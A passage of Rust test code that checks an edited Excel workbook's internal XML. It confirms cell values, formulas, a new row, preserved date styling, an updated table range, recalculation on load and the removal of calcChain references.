    assert!(edited.done[1].contains("from row 4"), "{:?}", edited.done);
    let sheet = part(space.path(), &edited.path, "xl/worksheets/sheet1.xml");
    for expected in [
        r#"<c r="B2" s="1"><v>14.5</v></c>"#,
        r#"<c r="B3" s="2"><v>46379</v></c>"#,
        r#"<c r="E1" t="inlineStr"><is><t>à &amp; b</t></is></c></row>"#,
        r#"<c r="D2"><f>B2+1</f></c></row>"#,
        r#"<c r="C3"><f t="shared" si="0"/></c>"#,
        r#"<row r="4"><c r="B4" s="2"><v>11</v></c></row>"#,
    ] {
        assert!(sheet.contains(expected), "{expected} is missing in {sheet}");
    }
    // The date keeps the border of its cell.
    let styles = part(space.path(), &edited.path, "xl/styles.xml");
    assert!(
        styles.contains(r#"<cellXfs count="3">"#)
            && styles.contains(r#"<xf borderId="7" numFmtId="14" applyNumberFormat="1"/>"#),
        "{styles}"
    );
    let table = part(space.path(), &edited.path, "xl/tables/table1.xml");
    assert_eq!(table.matches(r#"ref="A1:C4""#).count(), 2, "{table}");
    assert!(part(space.path(), &edited.path, "xl/workbook.xml").contains(r#"fullCalcOnLoad="1""#));
    for name in ["[Content_Types].xml", "xl/_rels/workbook.xml.rels"] {
        assert!(!part(space.path(), &edited.path, name).contains("calcChain"));
    }
}
